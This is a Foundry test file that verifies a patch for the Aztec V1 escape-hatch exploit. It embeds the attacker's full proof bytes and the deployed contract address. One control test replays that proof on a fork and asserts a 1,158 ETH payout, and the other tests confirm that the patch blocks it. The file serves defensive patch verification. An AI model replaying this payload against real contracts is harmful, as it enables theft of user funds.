// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Aztec V1 escape-hatch exploit (Jun 2026), ETH leg.
//
// The fix (patch/fix.diff): RollupProcessor.validateMerkleRoots() rejects proofs whose
// header declares rollup size 0. Size 0 makes the TurboVerifier check the proof against
// the standalone escape hatch circuit's key (EscapeHatchVk); Aztec Labs traced the
// exploit to that circuit, which never ties the root used for note membership to the
// old_data_root public input. Aztec removed the circuit and the size-0 case in
// aztec-connect PR #402; the deployed V1 contract never got that change.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-06-AztecEscapeHatch_exp --match-path test/AztecEscapeHatch_patch.sol -vv

interface IAztecRollupV1 {
    function escapeHatch(bytes calldata proofData, bytes calldata signatures, bytes calldata viewingKeys) external;
    function escapeBlockLowerBound() external view returns (uint256);
    function escapeBlockUpperBound() external view returns (uint256);
    function getEscapeHatchStatus() external view returns (bool, uint256);
    function nextRollupId() external view returns (uint256);
    function dataRoot() external view returns (bytes32);
}

address constant ATTACKER = 0x6952d9246e9aFE8B887B2877225163436F78E97F;
IAztecRollupV1 constant ROLLUP = IAztecRollupV1(0x737901bea3eeb88459df9ef1BE8fF3Ae1B42A2ba);

contract AztecEscapeHatchPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x737901bea3eeb88459df9ef1be8ff3ae1b42a2ba.hex";

    // The attacker's ETH-leg proof from test/AztecEscapeHatch_exp.sol (rollupId 0x1187, rollup size 0).
    bytes constant PROOF_ETH = hex"0000000000000000000000000000000000000000000000000000000000001187000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000e5080184bea7d9493cd9a5efb6b679d04066a8c92a34ac8ec150e9635133c6010977b2fb084d87a457db0ad70a86db0dfb4ed8da7993ad285c8b462b9f4c10418198e1bb500220ec0322c30871a10ba077023e3b59756525a388c716af9885fca63c429627e94146837d2797339bfaba749d418ca0ab9d729ae607c56fde50058f9000942a9a79290a578284f92a06796564b4adaf233d41afc3bef5b9d982bc1e2e6195163570c3d252089786cd1cae2ffca424385ad041fa305137871368686814b000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000003ec67a70a72e580000000000000000000000000000000000000000000000000000000000000000000010ba393c1132bdb93b298c28715e1651899570106fd51d39cfdc49f3baad0e8c23a2106cd33cdb0933bdd33d937c2f63425335090909084da4fc4d1e1b40898910ba393c1132bdb93b298c28715e1651899570106fd51d39cfdc49f3baad0e8c23a2106cd33cdb0933bdd33d937c2f63425335090909084da4fc4d1e1b40898925662f004e52424b71a90da45d4701dfb4c0cbae16c2017c7a3998e36e54df5b00804af5bff25ce2229d87a8297abfe7ea5bd3b669c6bb8e5901686973084a5e0bed7ec58f5c95336e05a99ec87da656894fda9347ecf9351add8066e9224eb00000000000000000000000006952d9246e9afe8b887b2877225163436f78e97f19757ea4be47eb0e866465b723e020d210976c9d44c1309074aa89d458600ea12f5e826956c4da48d2228620f4d18af50c475a109ba8b25380a10216c2bd9b5a022a67873de92725b8a55eb54ceb02b2939247fccccd61d601c00b161b32b34f115b3ac9bdb3e431b0f33564dc462ffd80a0c35deb76ef1067d19ddf9cb297d112b60400ff5627b955d148542dd798d48e6e8296940ec55fc92b49e951715cc727157d31b21f130c0b80f9989fce160542d115e7e2299b50bbc3b7d5a4cc5c0017b7da73ffb40d8a17fb2e6a0faa231e81ea851069e20397d6a9bf84e14a5a2524229bc91a7338b3fe07ea575b96f3c4ce9d72dae9777272cb8ff201d6110ad50b4512cbd7acfeebf27a64018fe1fafb4eaf11185649119830fdfa361fa5b8f92d245acc451c1aaea7bf2fdf5ca4796bf325252cb75a892dcec7bb11f0a5cf6e238ac432a02ebd06e71549cd22fb2a464809f552c97aa21352090326433724ea098a3d00ed9e95d9d7c30bfe53520b3ae8dc9b382c1940eb5fdd2696422fb1a505e372ddfec4d9adc92e2aa79a0c1ef9bc6bd19eda13c7b22786b1220e9fda8c1a56291320033c1166997bf24b13d7aefadcc2bcde7775749834daea1b7839b821b30df87110a9abd7762a4a977c9b091df7bbe9c3ad7f73d205e1da520e2faf2a13fbf5dbaefc3eee7cb1b7e68db9975f0f320af77c5cd46ce9313b12548d000192c76a318ec836bc96ecba9eca929b4861050ba06685435e6fdf5923e137cb27174a7e33b4af2a6b0e966700314f90e78eedd202dcb5342b31a594c596f7101e4b9a249861c2d2a6402be162efd84d62a8d36d48ed81e296f14f2ef2652d0218d96c370301522a46e365ca8021d08669d4008ef04fa485d875d2930b0c6bf5188345440456fc9f4ac52d279526c00fde8d884fa1be42b4abd9f8009607a7e80b17a3a4dbbac09f1ae15e07b1ea2d5d526a3c98e1f85115cc778b9b126da6b02f4dc9c9029682d99546d4ffdeb5b02a5f0b681ebc2ff59ab508a75ff2a1637c19495595eca55480489667cfb89ab8ca4b27b4687cb4dcfcec5e8dec2b20f5b808052832d341b011b41d757c8ecefd007667d2b915d3ab4a27938ccf937514272969fff300c6cc84422982c01115f4ec4cd31ba10b0b2e54548a195335123e86112790e76703cf7c0a506192430377cf2e194a657415204afc14bc249a502d132025725eb588cb91a79d3e8b4e1d5afd4a6c23cb3f8d8aff9d8c0d15e377d24528be730816aea0456b9dcbaaea7bdca504a849f2d7707902b3c06f37c89705d7134bb67236ad07cc29a0038a98282ed88e509dcf004764e82f425d0e742dd53d17ecf5bfbd58d3b1934b337ce7732c49e2777723dd4687418fa3d9985ed267b51c3351ec0c063098c1ba1efe2cfb6e50aff15b2572f6ae78c22c1f8c8c69ddfb1c183ae14a62fbbadfe72b32ddf2061d5a84ab00eb3af41cd24a8a6e46d122fe2ea871d1aadb441338523e1ef599d360405788859ab780e945669fa217749cfc003bd1d46b7f6dc0513aed0c496c97b8221c7ddc81e866b298fb52adc4998ecc24144e667dee4d810044ae0179d9979971ae67a83e3eb379db08d8bebc5a1b0b1434d22574e567d8f53b9301a96030f68d60ba97a891ccaeabe3cbb967de7fbc15d6c8fd3ad7bc2233ffbc731eedd690ae9901a0d332edf9f0e0baa9ee95cc72";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 25_339_093);
        vm.label(ATTACKER, "Attacker");
        vm.label(address(ROLLUP), "AztecRollup");
    }

    function _applyPatch() internal {
        vm.etch(address(ROLLUP), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The same proof with the rollup-size word (bytes 0x20..0x40 of the header) replaced.
    function _withRollupSize(uint256 size) internal pure returns (bytes memory p) {
        p = PROOF_ETH;
        assembly {
            mstore(add(p, 0x40), size)
        }
    }

    /// Control: on the original code the escape hatch pays the attacker 1,158 ETH.
    function test_vulnerable_escapeHatchDrainsEth() public {
        uint256 attackerBefore = ATTACKER.balance;
        uint256 rollupBefore = address(ROLLUP).balance;

        vm.prank(ATTACKER);
        ROLLUP.escapeHatch(PROOF_ETH, "", "");

        emit log_named_decimal_uint("vulnerable: attacker profit (ETH)", ATTACKER.balance - attackerBefore, 18);
        emit log_named_decimal_uint("vulnerable: rollup lost (ETH)", rollupBefore - address(ROLLUP).balance, 18);
        assertEq(ATTACKER.balance - attackerBefore, 1158 ether, "attacker paid 1,158 ETH");
        assertEq(ROLLUP.nextRollupId(), 4488, "proof accepted as rollup 4487");
    }

    /// Same attack against the patched code: rejected before the verifier, nothing paid out.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 attackerBefore = ATTACKER.balance;
        uint256 rollupBefore = address(ROLLUP).balance;
        bytes32 rootBefore = ROLLUP.dataRoot();
        (bool isOpen,) = ROLLUP.getEscapeHatchStatus();
        assertTrue(isOpen, "escape hatch window is open at the attack block");

        vm.prank(ATTACKER);
        vm.expectRevert(bytes("Rollup Processor: ESCAPE_HATCH_CIRCUIT_DISABLED"));
        ROLLUP.escapeHatch(PROOF_ETH, "", "");

        emit log_named_decimal_uint("patched: rollup ETH before", rollupBefore, 18);
        emit log_named_decimal_uint("patched: rollup ETH after", address(ROLLUP).balance, 18);
        assertEq(ATTACKER.balance, attackerBefore, "attacker gains nothing");
        assertEq(address(ROLLUP).balance, rollupBefore, "pooled ETH stays in the rollup");
        assertEq(ROLLUP.nextRollupId(), 4487, "no rollup committed");
        assertEq(ROLLUP.dataRoot(), rootBefore, "data root unchanged");
    }

    /// The escape hatch itself stays usable: a proof declaring a regular rollup-circuit size
    /// passes the header checks and is handed to the verifier (which rejects this one only
    /// because it is not a valid proof for the 1-tx rollup circuit).
    function test_patched_escapeHatchStillVerifiesRollupCircuitProofs() public {
        _applyPatch();
        bytes memory sizeOne = _withRollupSize(1);
        vm.prank(ATTACKER);
        vm.expectRevert(bytes("proof verification failed"));
        ROLLUP.escapeHatch(sizeOne, "", "");
        assertEq(ROLLUP.nextRollupId(), 4487, "nothing committed");
    }

    /// The escape-hatch window logic is unchanged: outside the window the hatch is closed.
    /// (Deposit flows cannot be exercised here: the local snapshot only holds the storage
    /// the attack touched, so the asset arrays read as empty.)
    function test_patched_escapeHatchWindowUnchanged() public {
        _applyPatch();
        uint256 upper = ROLLUP.escapeBlockUpperBound();
        uint256 lower = ROLLUP.escapeBlockLowerBound();
        assertGt(lower, 0);
        vm.roll(block.number - (block.number % upper)); // start of a cycle: hatch closed
        (bool isOpen,) = ROLLUP.getEscapeHatchStatus();
        assertFalse(isOpen, "hatch closed at the start of a cycle");
        vm.prank(ATTACKER);
        vm.expectRevert(bytes("Rollup Processor: ESCAPE_BLOCK_RANGE_INCORRECT"));
        ROLLUP.escapeHatch(_withRollupSize(1), "", "");

        vm.roll(block.number + lower); // first block of the open window
        (isOpen,) = ROLLUP.getEscapeHatchStatus();
        assertTrue(isOpen, "hatch open again from escapeBlockLowerBound");
        emit log_named_uint("escapeBlockLowerBound", lower);
        emit log_named_uint("escapeBlockUpperBound", upper);
    }
}
